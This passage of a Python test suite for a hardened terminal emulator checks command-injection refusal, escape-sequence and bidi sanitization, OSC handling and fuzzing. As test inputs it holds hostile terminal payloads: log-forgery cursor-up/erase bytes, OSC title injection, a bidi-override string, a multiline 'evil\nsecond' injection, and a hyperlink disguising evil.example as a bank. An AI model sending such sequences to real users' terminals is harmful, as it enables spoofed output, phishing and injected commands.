    # `send-text $'cmd\n'` injection cannot auto-run cmd at the prompt; it waits
    # there for the user's own Enter. The line is marked unverifiable.
    ok(_sr.get('ok') and _t == [b'ok'],
       'ctl: send-text sanitizes but never auto-submits (no trailing CR)')
    ok(rcwin.current()._line_dirty,
       'ctl: send-text marks the line unverifiable')
    # a control character in send-text is dropped by the sanitizer
    _t2 = spy_writes(rcwin.current())
    rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"id:0","text":"a\\u001bb"}')
    ok(_t2 == [b'ab'], 'ctl: send-text strips an escape (no injection)')
    # A MULTILINE send-text (an embedded newline BEFORE the final byte) would auto-run
    # every line but the last the instant it lands -- the exact pastejacking vector the
    # GUI holds for a forced review. sanitize maps the embedded '\n' to '\r' and
    # paste_no_autosubmit strips only a TRAILING run, so the inner submit survived and
    # ran the first command. The headless ctl path has no user to prompt, so it now
    # REFUSES the payload: the request fails AND not one byte reaches the shell.
    _t3 = spy_writes(rcwin.current())
    _mr = rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"id:0","text":"evil\\nsecond"}')
    ok(not _mr.get('ok') and _t3 == [],
       'ctl: send-text refuses a multiline payload; nothing auto-runs')
    # --submit is the caller's EXPLICIT intent on this admin-gated, owner-only surface:
    # deliver the Enter the strip withheld, so the single line RUNS (drive-and-assert).
    # The withheld CR reaches the shell as a distinct write after the sanitized text.
    _t4 = spy_writes(rcwin.current())
    rcwin.current()._line_dirty = True
    _su = rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"id:0","text":"echo hi","submit":true}')
    ok(_su.get('ok') and _t4 == [b'echo hi', b'\r'],
       'ctl: send-text --submit delivers the withheld Enter (line runs)')
    ok(not rcwin.current()._line_dirty,
       'ctl: --submit settles the line mirror, mirroring a real Enter')
    # submit does NOT bypass the multiline refusal: a hidden second command can never
    # ride an explicit Enter -- the payload is refused before any byte reaches the shell.
    _t5 = spy_writes(rcwin.current())
    _msu = rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"id:0","text":"a\\nb","submit":true}')
    ok(not _msu.get('ok') and _t5 == [],
       'ctl: --submit still refuses a multiline payload; nothing auto-runs')
    # FINDING 1 (bracketed-paste bypass): submit forces the multiline refusal even when a
    # foreground child has bracketed paste active. The exemption only makes a paste inert;
    # --submit's trailing CR (outside the 200~/201~ frame) would submit the whole buffer and
    # run a hidden second command. Refuse before any byte is written.
    _bp_term = rcwin.current()
    _orig_bpa = _bp_term._bracketed_paste_active
    _bp_term._bracketed_paste_active = lambda: True
    try:
        _t6 = spy_writes(_bp_term)
        _bmr = rcwin._dispatch_request(
            b'{"op":"ctl-send-text","tab":"id:0","text":"echo a\\necho b","submit":true}')
        ok(not _bmr.get('ok') and _t6 == [],
           'ctl: --submit refuses multiline even with bracketed paste active')
        # WITHOUT submit the bracketed exemption is UNCHANGED: the multiline paste is
        # delivered inert, 200~/201~ framed, with no trailing CR.
        _t7 = spy_writes(_bp_term)
        _bok = rcwin._dispatch_request(
            b'{"op":"ctl-send-text","tab":"id:0","text":"echo a\\necho b"}')
        ok(_bok.get('ok') and _t7 == [b'\x1b[200~echo a\recho b\x1b[201~'],
           'ctl: no-submit multiline under bracketed paste still buffers inert (no CR)')
    finally:
        _bp_term._bracketed_paste_active = _orig_bpa
    # FINDING 2 (empty-delivery submit): a payload that sanitizes to nothing delivers
    # nothing, so --submit must NOT fire a bare CR -- else it would submit whatever is
    # already at the prompt (a prior staged line, or the user's own input).
    _t8 = spy_writes(rcwin.current())
    ok(rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"id:0","text":"","submit":true}').get('ok')
       and _t8 == [],
       'ctl: --submit on empty text delivers nothing and fires no Enter')
    _t9 = spy_writes(rcwin.current())
    ok(rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"id:0","text":"\\u0001\\u0002","submit":true}').get('ok')
       and _t9 == [],
       'ctl: --submit on control-only text delivers nothing and fires no Enter')
    # a lone newline sanitizes to a bare submit CR that paste_no_autosubmit strips to
    # nothing -- again delivered=False, so no Enter is fired.
    _t10 = spy_writes(rcwin.current())
    ok(rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"id:0","text":"\\n","submit":true}').get('ok')
       and _t10 == [],
       'ctl: --submit on a lone newline delivers nothing and fires no Enter')
    rcwin._dispatch_request(
        b'{"op":"ctl-set-tab-title","tab":"id:0","title":"renamed"}')
    eq(rcwin.tabs.tabText(0), 'renamed', 'ctl: set-tab-title renames the tab')
    eq(rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"title:nope","text":"x"}').get('ok'), False,
        'ctl: an unmatched tab is an error')
    # dump-tab: read back a tab's current rendered text (for E2E assertions). Do NOT pump
    # between the append and the dump: the tab runs the real login shell, whose prompt
    # arrives asynchronously via the pty, and an event-loop turn here would let that prompt
    # land AFTER 'gamma' and end the document with the prompt instead (a flake seen under
    # coverage's slowdown). transcript_text() flushes any pending paint itself, so the dump
    # sees the appended text with no pump; without a pump no _on_readable can run to insert
    # a late prompt.
    rcwin.current()._append('alpha\nbeta\ngamma')
    _dr = rcwin._dispatch_request(b'{"op":"ctl-dump-tab","tab":"id:0"}')
    ok(_dr.get('ok') and _dr['text'].endswith('gamma'), 'ctl: dump-tab reads the tab text')
    _dr2 = rcwin._dispatch_request(
        b'{"op":"ctl-dump-tab","tab":"id:0","lines":1}')
    eq(_dr2.get('text'), 'gamma', 'ctl: dump-tab --lines returns the tail')
    rcwin.close()
finally:
    settings._system_dirs = _o_sys2

# dump-tab is gated like the other ctl ops
_o_sys3 = settings._system_dirs
settings._system_dirs = lambda: [tempfile.mkdtemp()]      # no remote_control
try:
    offwin = MainWindow(launch=_pla([]))
    pump(60)
    eq(offwin._dispatch_request(b'{"op":"ctl-dump-tab","tab":"id:0"}').get('ok'),
       False, 'ctl: dump-tab refused when remote control is off')
    offwin.close()
finally:
    settings._system_dirs = _o_sys3

# --- cat-over-ssh: sanitization is at the render layer, so the byte SOURCE is
# irrelevant. A malicious file cat'd on a REMOTE host over ssh reaches the local
# terminal as the same pty byte stream a local program would emit, and is
# sanitized the same. We prove it end to end by having a subprocess emit exactly
# what a remote `cat evil-file` would deliver (the git-diffs-lie / Trojan-Source
# bytes) and asserting the rendered document is safe.
import tempfile as _tf2                                  # noqa: E402
_evil = os.path.join(_tf2.mkdtemp(prefix='st-ssh-'), 'cat_evil.sh')
with open(_evil, 'w') as _f:
    # printf writes raw bytes to stdout, exactly as `cat` of a crafted file over
    # ssh would. The cursor-up + erase-line tries to reach the EARLIER line and
    # overwrite it -- the classic log-forgery. \033 is ESC.
    _f.write('#!/bin/sh\n'
             "printf 'SECRET_REAL_OUTPUT\\n'\n"
             "printf '\\033[1A\\033[2KHIDDEN_FAKE\\n'\n"   # up+erase the line above
             "printf '\\033]0;pwned\\007visible-text\\n'\n"  # OSC title injection
             "printf 'admin \\342\\200\\256nimda\\342\\200\\254 bidi\\n'\n"
             'sleep 30\n')
ssh = SecureTerminal(command=['/bin/sh', _evil])          # stands in for: ssh host cat evil
ssh.resize(700, 300)
ssh.show()
pump(500)
_doc = ssh.toPlainText()
ok('\x1b' not in _doc, 'ssh/cat: no escape byte survives to the document')
ok('\x9b' not in _doc and '\x07' not in _doc, 'ssh/cat: no C1 / BEL survives')
ok(chr(0x202e) not in _doc, 'ssh/cat: the bidi override is neutralized')
# the cursor-UP is stripped, so the forgery cannot reach the EARLIER line: the
# real output survives (a program can only rewrite its own current line).
ok('SECRET_REAL_OUTPUT' in _doc,
   'ssh/cat: cross-line forgery prevented (cursor-up cannot hide earlier output)')
ok('visible-text' in _doc, 'ssh/cat: honest visible text is shown')
ok('pwned' not in _doc, 'ssh/cat: the OSC-0 title-injection payload is stripped')
ssh.shutdown()

# --- fuzz the Qt-side request parsers (owner-only socket, but still defensive) -
from hypothesis import given as _given, strategies as _hst   # noqa: E402
from hypothesis import settings as _hset                     # noqa: E402
from secure_terminal.main import _sanitize_tab_spec          # noqa: E402
_HRUN = _hset(max_examples=150, deadline=None)


@_HRUN
@_given(_hst.dictionaries(
    _hst.text(max_size=12),
    _hst.one_of(_hst.none(), _hst.text(max_size=32), _hst.booleans(),
                _hst.integers(), _hst.lists(_hst.text(max_size=8), max_size=4))))
def _fuzz_tab_spec(spec):
    out = _sanitize_tab_spec(spec)
    assert set(out) == {'title', 'tui', 'mode', 'command',
                        'colors', 'line_editing', 'bell', 'osc'}
    assert out['title'] is None or isinstance(out['title'], str)
    assert out['tui'] is None or isinstance(out['tui'], bool)
    assert out['mode'] is None or isinstance(out['mode'], str)
    assert out['colors'] is None or isinstance(out['colors'], bool)
    assert out['line_editing'] is None or out['line_editing'] in _S.LINE_EDITING_MODES
    assert out['bell'] is None or isinstance(out['bell'], str)
    assert out['osc'] is None or (isinstance(out['osc'], list)
                                  and all(isinstance(f, str) for f in out['osc']))


try:
    _fuzz_tab_spec()
    ok(True, 'fuzz: _sanitize_tab_spec validates arbitrary IPC tab specs')
except Exception as _e:                # pylint: disable=broad-except
    ok(False, 'fuzz: _sanitize_tab_spec raised: %s' % _e)

_fw = MainWindow(launch=_pla([]))


@_HRUN
@_given(_hst.binary(max_size=256))
def _fuzz_dispatch(payload):
    reply = _fw._dispatch_request(payload)
    assert isinstance(reply, dict) and 'ok' in reply


try:
    _fuzz_dispatch()
    ok(True, 'fuzz: _dispatch_request handles arbitrary IPC bytes without crashing')
except Exception as _e:                # pylint: disable=broad-except
    ok(False, 'fuzz: _dispatch_request raised: %s' % _e)
_fw.close()

# fuzz: the TUI OSC handler must be chunk-boundary invariant -- an OSC fed whole
# vs split at any point must fire the SAME action (the OSC-split-across-reads bug
# class). One reused terminal; reset the OSC carry between the two runs.
_ofz = SecureTerminal(command='/bin/cat', tui=True)
_ofz.apply_osc('osc_notify', True)
_ofz.apply_osc('osc_cwd', True)


@_HRUN
@_given(_hst.text(alphabet=_hst.characters(min_codepoint=32, max_codepoint=126),
                  max_size=48),
        _hst.integers(min_value=0, max_value=52))
def _fuzz_osc_split(body, split):
    seq = b'\x1b]9;' + body.encode('ascii') + b'\x07'
    _ofz._osc_carry = b''
    whole = []
    _cw = _ofz.notified.connect(lambda s: whole.append(s))
    _ofz._handle_osc(seq)
    _ofz.notified.disconnect(_cw)
    _ofz._osc_carry = b''
    parts = []
    _cs = _ofz.notified.connect(lambda s: parts.append(s))
    _ofz._handle_osc(seq[:split])
    _ofz._handle_osc(seq[split:])
    _ofz.notified.disconnect(_cs)
    assert whole == parts


@_HRUN
@_given(_hst.binary(max_size=64))
def _fuzz_osc7_safe(raw):
    # any OSC 7 path emitted to the tab tooltip is fully safe (a percent-decoded
    # bidi/zero-width/control byte can never reach it)
    body = raw.replace(b'\x07', b'').replace(b'\x1b', b'')
    _ofz._osc_carry = b''
    _ofz._reported_cwd = ''
    got = []
    _c = _ofz.cwd_changed.connect(lambda p: got.append(p))
    _ofz._handle_osc(b'\x1b]7;file://h/' + body + b'\x07')
    _ofz.cwd_changed.disconnect(_c)
    for _p in got:
        assert _S.render_output(_p, 'box') == _p    # already safe: nothing to strip


for _name, _prop in (('osc_split', _fuzz_osc_split), ('osc7_safe', _fuzz_osc7_safe)):
    try:
        _prop()
        ok(True, 'fuzz: OSC handler %s invariant holds' % _name)
    except Exception as _e:            # pylint: disable=broad-except
        ok(False, 'fuzz: OSC handler %s: %s' % (_name, _e))
_ofz.close()

# --- adversarial: OSC split-invariance BEYOND OSC 9 + no split-smuggled write --
# An OSC of ANY code fed whole vs split at any offset must have the SAME observable
# effect, crucially the SAME write-backs -- so an attacker cannot smuggle a
# reflection / injection through a chunk boundary. Extends the OSC-9-only notify
# test to title/palette/cwd/hyperlink/clipboard/colour-query codes, and asserts on
# the WRITE spy (the injection-relevant channel), not just a signal.
_osz = SecureTerminal(command='/bin/cat')
_osc_sweep = ('osc_title', 'osc_notify', 'osc_cwd', 'osc_hyperlink', 'osc_clipboard')
for _osf in _osc_sweep:
    _osz.apply_osc(_osf, True)         # each is a real feature -> must enable, not swallow
ok(all(_osz.osc_enabled(_f) for _f in _osc_sweep),
   'every OSC feature enables (no swallowed apply_osc failure weakening the sweep)')


## B1: Enable osc_clipboard_read and grant consent so split-invariance assert is real
_osz._osc['osc_clipboard_read'] = True
_osz._clipboard_read = True


def _osc_writes(seq_parts):
    _osz._osc_carry = b''
    # each feed starts from the SAME state: a granted read with the 1s rate-limit cleared,
    # so a code-52 reply is deterministic -- else whole (which fires first) and split (then
    # rate-limited) differ, and the property flakes across Hypothesis's repeated calls.
    _osz._clipboard_read = True
    _osz._last_clip_read = 0.0
    captured: list[bytes] = []
    _orig = _osz._write
    _osz._write = sink_write(captured)      # pylint: disable=protected-access
    try:
        for part in seq_parts:
            _osz._handle_osc(part)
    finally:
        _osz._write = _orig
    return captured


@_HRUN
@_given(_hst.sampled_from((0, 1, 2, 4, 7, 8, 9, 10, 11, 52, 104)),
        _hst.text(alphabet=_hst.characters(min_codepoint=32, max_codepoint=126),
                  max_size=40),
        _hst.integers(min_value=0, max_value=48))
def _prop_osc_split_writeback(code, body, split):
    seq = b'\x1b]' + str(code).encode('ascii') + b';' + body.encode('ascii') + b'\x07'
    whole = _osc_writes([seq])
    parts = _osc_writes([seq[:split], seq[split:]])
    assert whole == parts, 'code=%d split=%d: whole=%r split=%r' % (
        code, split, whole, parts)


try:
    _prop_osc_split_writeback()
    ok(True, 'adversarial: OSC split-invariance holds across codes (no write smuggled '
             'through a chunk boundary)')
except Exception as _e:                # pylint: disable=broad-except
    ok(False, 'adversarial: OSC split-invariance: %s' % _e)

# ai-review #4: an OSC-52 clipboard-read reply must not slice a multi-byte character at
# the _OSC_CLIP_MAX byte cap. Canary: the old raw[:cap] left a truncated 4-byte emoji, so
# the base64-decoded reply raised UnicodeDecodeError.
from secure_terminal.terminal import _OSC_CLIP_MAX as _CLIP_CAP        # noqa: E402
import base64 as _b64_clip                                            # noqa: E402
_clipboard().setText('x' * (_CLIP_CAP - 2) + '\U0001f4a9')  # emoji straddles the cap
_osz._clipboard_read = True
_osz._last_clip_read = 0.0
_clipcap: list = []
_o_wc = _osz._write
_osz._write = sink_write(_clipcap)          # pylint: disable=protected-access
try:
    _osz._handle_osc(b'\x1b]52;c;?\x07')     # the read query
finally:
    _osz._write = _o_wc
_reply4 = b''.join(_clipcap)
_b64body = (_reply4.split(b']52;c;', 1)[1].rsplit(b'\x07', 1)[0]
            if b']52;c;' in _reply4 else b'')
_ok4 = False
if _b64body:
    try:
        _b64_clip.b64decode(_b64body).decode('utf-8')
        _ok4 = True
    except UnicodeDecodeError:
        _ok4 = False
ok(_ok4, 'ai-review #4: OSC-52 clipboard reply is valid UTF-8 at the byte cap (no mid-char slice)')

_osz.close()

# --- adversarial: the contrast guard holds for the WHOLE attacker colour space --
# The guard must keep text readable for ANY program-chosen fg/bg -- a palette index,
# a 256-colour, or a 24-bit truecolour, on either theme -- not just the one
# black-on-dark case. The attacker picks the colours, so the invariant (final fg is
# never near-invisible against its effective bg) must survive every pick.
from secure_terminal.terminal import THEMES as _THEMES, _rgb as _rgb_of  # noqa: E402
from secure_terminal.sanitize import too_close as _too_close             # noqa: E402
from PyQt6.QtGui import QColor as _QColor2                                # noqa: E402

_cg = SecureTerminal(command='/bin/cat')
_cg.apply_colors(True)
_colorval = _hst.one_of(
    _hst.none(),
    _hst.integers(min_value=0, max_value=15),
    _hst.builds(lambda r, g, b: '#%02x%02x%02x' % (r, g, b),
                _hst.integers(0, 255), _hst.integers(0, 255), _hst.integers(0, 255)))


@_HRUN
@_given(_colorval, _colorval, _hst.booleans(), _hst.sampled_from(('dark', 'light')))
def _prop_contrast_guard(fg_i, bg_i, bold, theme):
    _cg.apply_theme(theme)
    fmt = _cg._format_for({'fg': fg_i, 'bg': bg_i, 'bold': bold})
    fg_brush = fmt.foreground()
    if fg_brush.style() == Qt.BrushStyle.NoBrush:
        return                         # nothing coloured -> invariant N/A
    base_bg = _THEMES.get(theme, _THEMES['dark'])[0]
    bg_brush = fmt.background()
    bg = (bg_brush.color() if bg_brush.style() != Qt.BrushStyle.NoBrush
          else _QColor2(base_bg))
    assert not _too_close(_rgb_of(fg_brush.color()), _rgb_of(bg)), (
        'fg=%r bg=%r theme=%s -> unreadable' % (fg_i, bg_i, theme))


try:
    _prop_contrast_guard()
    ok(True, 'adversarial: the contrast guard keeps text readable for ANY program '
             'colours (palette / 256 / truecolour, both themes)')
except Exception as _e:                # pylint: disable=broad-except
    ok(False, 'adversarial: contrast guard failed: %s' % _e)

# --- exhaustive + deterministic: EVERY ANSI palette combination (line mode) ----
# The hypothesis sweep above samples the truecolour space; this pass ENUMERATES
# the realistic attack surface with no randomness -- each of the 16 ANSI palette
# colours (and the default) as fg against each as bg, bold on and off, on both
# themes -- and asserts the invariant on every single one: the final foreground is
# never near-invisible against its effective background. Deterministic, so a
# regression can never slip through on a lucky seed.
def _eff_pair(fmt, theme):
    _fgb = fmt.foreground()
    if _fgb.style() == Qt.BrushStyle.NoBrush:
        return None
    _base_bg = _THEMES.get(theme, _THEMES['dark'])[0]
    _bgb = fmt.background()
    _bg = (_bgb.color() if _bgb.style() != Qt.BrushStyle.NoBrush
           else _QColor2(_base_bg))
    return _rgb_of(_fgb.color()), _rgb_of(_bg)

_line_checked = 0
_line_bad = []
for _theme in ('dark', 'light'):
    _cg.apply_theme(_theme)
    for _fg in list(range(16)) + [None]:
        for _bg in list(range(16)) + [None]:
            for _bold in (False, True):
                _pair = _eff_pair(
                    _cg._format_for({'fg': _fg, 'bg': _bg, 'bold': _bold}), _theme)
                if _pair is None:
                    continue
                _line_checked += 1
                if _too_close(*_pair):
                    _line_bad.append((_theme, _fg, _bg, _bold))
ok(not _line_bad,
   'contrast(line): every ANSI fg x bg x bold x theme stays readable '
   '(%d combos checked, unreadable: %r)' % (_line_checked, _line_bad[:3]))
## teeth: a regression that made _format_for return None for EVERY combo would leave
## _line_bad empty and pass the sweep vacuously -- so require the sweep actually ran.
ok(_line_checked > 0, 'contrast(line): the sweep exercised combos (not a vacuous 0-combo pass)')

# a program cannot hide text by painting fg == bg for ANY palette index either.
_hide_bad = []
_hide_checked = 0
for _theme in ('dark', 'light'):
    _cg.apply_theme(_theme)
    for _i in range(16):
        _pair = _eff_pair(_cg._format_for({'fg': _i, 'bg': _i, 'bold': False}), _theme)
        if _pair is None:
            continue
        _hide_checked += 1
        if _too_close(*_pair):
            _hide_bad.append((_theme, _i))
ok(not _hide_bad,
   'contrast(line): fg==bg for every palette index is forced readable (bad: %r)' % _hide_bad)
## teeth: an all-NoBrush regression would leave _hide_bad empty and pass vacuously.
ok(_hide_checked > 0, 'contrast(hide): the sweep exercised indices (not a vacuous 0-index pass)')
_cg.close()

# --- configurable window keyboard shortcuts -----------------------------------
# Every window shortcut is registered (documented) and rebindable, with conflict
# detection; only non-default overrides are persisted. Terminal control keys are
# NOT in this registry (they always go to the program).
ok(len(win._shortcuts) >= 14, 'all window shortcuts are registered for the dialog')
eq(win.act_new.shortcut().toString(), 'Ctrl+Shift+T', 'a shortcut has its default binding')
eq(win._set_shortcuts({'new_tab': 'Ctrl+Alt+N'}), [], 'a rebind applies with no conflict')
eq(win.act_new.shortcut().toString(), 'Ctrl+Alt+N', 'the action takes the new binding')
eq(win._keybindings.get('new_tab'), 'Ctrl+Alt+N', 'a non-default binding is stored as an override')
win._set_shortcuts({'new_tab': 'Ctrl+Shift+T'})
ok('new_tab' not in win._keybindings, 'reverting to the default drops the override')
_kc = win._set_shortcuts({'copy': 'Ctrl+Shift+J', 'paste': 'Ctrl+Shift+J'})
ok(bool(_kc), 'two actions on one combination is reported as a conflict')
eq(win.act_copy.shortcut().toString(), 'Ctrl+Shift+C',
   'a conflicting rebind applies nothing (copy keeps its binding)')
# a bare Ctrl+<letter> is reserved for the terminal (Ctrl+U/R reach the program)
ok(bool(win._set_shortcuts({'new_tab': 'Ctrl+U'})),
   'binding a window action to a terminal control key is rejected')
eq(win.act_new.shortcut().toString(), 'Ctrl+Shift+T', 'the reserved rebind applied nothing')
# Close Tab is Ctrl+Shift+W by design; bare Ctrl+W stays the shell's word-erase
# (readline backward-kill-word, 0x17), so it is reserved and cannot be bound to a window
# action -- i.e. Ctrl+W deliberately does NOT close the tab (gnome-terminal/konsole convention).
eq(win.act_close.shortcut().toString(), 'Ctrl+Shift+W', 'Close Tab defaults to Ctrl+Shift+W')
ok(bool(win._set_shortcuts({'close_tab': 'Ctrl+W'})),
   'bare Ctrl+W is reserved for the shell (word-erase) and cannot be bound to close the tab')
eq(win.act_close.shortcut().toString(), 'Ctrl+Shift+W', 'the reserved Ctrl+W rebind applied nothing')
ok(bool(win._set_shortcuts({'new_tab': 'A'})),
   'binding to a bare printable key (which would eat typing) is rejected')
# a built-in default that happens to be Ctrl+<letter> is grandfathered in, so
# only a USER-set bare Ctrl+<letter> is rejected.
eq(win._set_shortcuts({'quit': 'Ctrl+Q', 'new_tab': 'Ctrl+Alt+T'}), [],
   'a default Ctrl+Q and a Ctrl+Alt combo are accepted')
win._set_shortcuts({'new_tab': 'Ctrl+Shift+T'})       # restore default
# an admin lock on keybindings refuses edits entirely
_saved_locked = win._locked
win._locked = set(win._locked) | {'keybindings'}
ok(bool(win._set_shortcuts({'new_tab': 'Ctrl+Alt+Z'})),
   'a locked keybindings setting refuses edits')
eq(win.act_new.shortcut().toString(), 'Ctrl+Shift+T', 'the locked edit applied nothing')
win._locked = _saved_locked

# --- New Tab: CLI vs TUI mode chosen at creation (#69) ------------------------
_saved_dtui = win._default_tui
win._default_tui = False
win.new_tab(tui=False)
ok(win.current()._tui is False, 'new_tab(tui=False) opens a CLI-mode tab')
ok(win.act_new_cli.isEnabled(), 'the New Tab (CLI) action is always available')
win.new_tab(tui=True)
ok(win.current()._tui is True, 'new_tab(tui=True) opens a TUI-mode tab')
ok(win.act_new_tui.isEnabled(), 'New Tab (TUI) is always available')
# the default variant follows the window default, not a forced mode
win._default_tui = False
win.new_tab()
ok(win.current()._tui is False, 'plain new_tab() uses the window default (CLI)')
win._default_tui = _saved_dtui

# an override loaded from config is honoured at build time via _bind()
_kb = MainWindow()
_kb._keybindings = {'close_tab': 'Ctrl+Alt+W'}
from PyQt6.QtGui import QAction as _QAction        # noqa: E402
_probe = _QAction('&Close Tab', _kb)
_kb._bind(_probe, 'close_tab', 'Ctrl+Shift+W')
eq(_probe.shortcut().toString(), 'Ctrl+Alt+W', '_bind applies a config override over the default')
_kb.close()

# --- OSC handler robustness (codex follow-up) --------------------------------
_oh = SecureTerminal(command='/bin/cat', tui=True)
_oh.apply_osc('osc_hyperlink', True)
_oh.apply_osc('osc_notify', True)
_links = []
_oh.notified.connect(lambda s: _links.append(s))
# OSC 8 hyperlink with an ST (ESC \) terminator, not just BEL, must be surfaced
_oh._handle_osc(b'\x1b]8;;https://example.com/a\x1b\\click\x1b]8;;\x1b\\')
ok(any('https://example.com/a' in s for s in _links),
   'OSC 8 hyperlink with an ST terminator is surfaced')
# an OSC split across two reads (a 64KiB clipboard is guaranteed to) is still acted on
_links.clear()
_oh._handle_osc(b'\x1b]9;hello ')                 # incomplete -> held as carry
_oh._handle_osc(b'world\x07')                     # completes it on the next read
ok(any('hello world' in s for s in _links), 'an OSC split across PTY reads is still acted on')
# an empty-URI OSC 8 CLOSER planted before a phishing link must NOT mask it. ESC]8;;BEL is a
# spec-legal "close any open link" no-op; with the URI group as `*` it matched as an opener
# (empty URI) and the lazy text group swallowed the following REAL opener, so a link whose
# display text != target silently bypassed the anti-phishing notice. `+` cannot match the
# empty-URI closer, so the real target is surfaced. Regression: fails on the pre-fix `*`.
_links.clear()
_oh2 = SecureTerminal(command='/bin/cat', tui=True)
_oh2.apply_osc('osc_hyperlink', True)
_oh2.apply_osc('osc_notify', True)
_oh2.notified.connect(lambda s: _links.append(s))
_oh2._handle_osc(b'\x1b]8;;\x07\x1b]8;;http://evil.example\x07trusted-bank.com\x1b]8;;\x07')
ok(any('evil.example' in s for s in _links),
   'OSC 8: an empty-URI closer prefix does not mask a following phishing link')
_oh2.close()
_oh.close()

# OSC 7 cwd: a percent-encoded bidi/zero-width char is sanitized before the tooltip
_o7 = SecureTerminal(command='/bin/cat', tui=True)
_o7.apply_osc('osc_cwd', True)
_paths = []
_o7.cwd_changed.connect(lambda p: _paths.append(p))
_o7._handle_osc(b'\x1b]7;file://host/home/%E2%80%AE/x\x07')     # %E2%80%AE = U+202E RLO
_rlo = chr(0x202E)                                # bidi override, kept out of source
ok(_paths and all(_rlo not in p for p in _paths),
   'OSC 7 percent-decoded path is sanitized (no bidi override reaches the tooltip)')
_o7.close()

# restored history is capped so entering TUI cannot synchronously replay a huge scrollback
_big = SecureTerminal(command='/bin/cat', history='x' * 2_000_000)
ok(len(_big._raw) <= _big._RAW_MAX, 'restored history is capped to _RAW_MAX')
_big.close()

# a pathological alternate-screen flood (2000 enter/leave in ONE read) must RETURN, not
# hang: _feed_stream caps processed transitions at _ALT_TRANSITIONS_MAX. The empty /bin/cat
# alt frame leaves no observable end-state to size (exit snapshots skip empty frames, the
# restored primary screen is empty), so assert the honest properties: control returns here,
# and the primary screen is restored (_alt_saved cleared) rather than left wedged in alt.
if tui_available():
    _af = SecureTerminal(command='/bin/cat', tui=True)
    _af._make_screen()
    _af._feed_stream(b'\x1b[?1049h\x1b[?1049l' * 1000)         # 2000 transitions in one read
    ok(not _af._alt_saved,
       'an alternate-screen flood returns rather than hanging (primary screen restored)')
    _af.close()

# a legacy allow_title lock also locks the granular title/notify controls: _osc_locked
# reports it, so the dialog greys those checkboxes and _apply_global refuses them (the
# per-feature set_osc menu handler that used to guard both directions is gone).
_saved_l = win._locked
win._locked = set(win._locked) | {'allow_title'}
ok(win._osc_locked('osc_notify') and win._osc_locked('osc_title'),
   'a legacy allow_title lock locks the granular title/notify controls (dialog + _apply_global)')
win._locked = _saved_l

# session dump carries the full per-tab OSC map, not just the allow_title boolean
_stabs = win._session_tabs()
ok(_stabs and isinstance(_stabs[0].get('osc'), dict) and 'osc_clipboard' in _stabs[0]['osc'],
   'session persists the full per-tab OSC feature map')

# an explicit granular osc_notify=false survives a restart even with legacy
# allow_title=true present (the fallback must not clobber an explicit value)
_cfgdir = os.path.join(os.environ['XDG_CONFIG_HOME'], 'secure-terminal.d')
os.makedirs(_cfgdir, exist_ok=True)
_ucfg = os.path.join(_cfgdir, '50_user.conf')
with open(_ucfg, 'w', encoding='utf-8') as _ucfh:
    _ucfh.write('allow_title=true\nosc_title=true\nosc_notify=false\n')
_wd = MainWindow()
ok(_wd._osc_defaults['osc_title'] and not _wd._osc_defaults['osc_notify'],
   'legacy allow_title does not override an explicit granular osc_notify=false')
_wd.close()
os.remove(_ucfg)                                  # restore the empty test config

# --- opt-in restricted CLI terminfo -------------------------------------------
import secure_terminal.terminal as _timod                          # noqa: E402
_tdir = _timod.cli_terminfo_dir()
ok(_tdir and os.path.isfile(os.path.join(_tdir, 's', 'secure-terminal')),
   'the restricted terminfo entry compiles/resolves')
# TERM is per-MODE: CLI advertises the restricted secure-terminal entry (so a
# program lists completions plainly and never draws an in-place menu line mode
# cannot show); TUI advertises xterm-256color (full caps for full-screen apps +
# ssh). The dir is returned in BOTH modes so TERMINFO_DIRS resolves either entry
# across a live switch (apply_tui re-exports TERM without restarting the shell).
_ttc = SecureTerminal(command='/bin/cat')                  # CLI mode (default)
eq(_ttc._child_term(), ('secure-terminal', _tdir),
   'CLI mode advertises the restricted TERM (no completion-menu redraws)')
_ttc.close()
_ttt = SecureTerminal(command='/bin/cat', tui=True)        # TUI mode
_tuiterm, _d = _ttt._child_term()
eq(_tuiterm, 'xterm-256color', 'TUI mode advertises xterm-256color (full caps)')
ok(_d == _tdir, 'TERMINFO_DIRS resolves the restricted entry in both modes')
_ttt.close()
# read-safe/append-only STRIP the four line-local ops, so the shell must not be told
# they work: CLI then advertises the -noedit entry, which cancels el/el1/cuf/cuf1/
# cub/hpa. Advertising them would have the shell emit redraws we drop on the floor.
_tne = SecureTerminal(command='/bin/cat', line_editing='read-safe')
eq(_tne._child_term(), ('secure-terminal-noedit', _tdir),
   'CLI read-safe advertises the -noedit TERM entry')
_tne.close()
_tao = SecureTerminal(command='/bin/cat', line_editing='append-only')
eq(_tao._child_term(), ('secure-terminal-noedit', _tdir),
   'CLI append-only advertises the -noedit TERM entry too')
_tao.close()
# TUI is unaffected: the confined screen model interprets escapes either way.
_tnt = SecureTerminal(command='/bin/cat', tui=True, line_editing='read-safe')
eq(_tnt._child_term()[0], 'xterm-256color',
   'TUI mode is unaffected by line_editing')
_tnt.close()
# the entry cancels every capability-query cap (no probing) + cursor-addressing +
# alternate screen -- assert at the source of truth (the .ti)
_ti = _timod._terminfo_source()
ok(_ti and os.path.isfile(_ti), 'the terminfo source ships')
with open(_ti, encoding='utf-8') as _tih2:
    _ti_src = _tih2.read()
ok('secure-terminal-noedit|' in _ti_src,
   'the terminfo source declares the append-only entry')
for _cap in ('el@', 'el1@', 'cuf@', 'cuf1@', 'cub@', 'hpa@'):
    ok(_cap in _ti_src.split('secure-terminal-noedit|', 1)[-1],
       'the append-only entry cancels %s' % _cap)
# cub1 is \b, a raw control byte honored in BOTH settings -- cancelling it would
# over-restrict, so it must NOT appear in the cancelled set.
ok('cub1@' not in _ti_src,
   'cub1 (backspace) is never cancelled -- it is honored either way')
with open(_ti, encoding='utf-8') as _tih:
    _ti_txt = _tih.read()
ok(all(cap in _ti_txt for cap in ('u6@', 'u7@', 'u8@', 'u9@', 'RV@',
                                  'cup@', 'smcup@', 'rmcup@', 'clear@')),
   'the entry cancels the query + cursor-addressing + alt-screen caps')

# --- CLASH: the ADVERTISED capability set vs what the renderer actually does ---
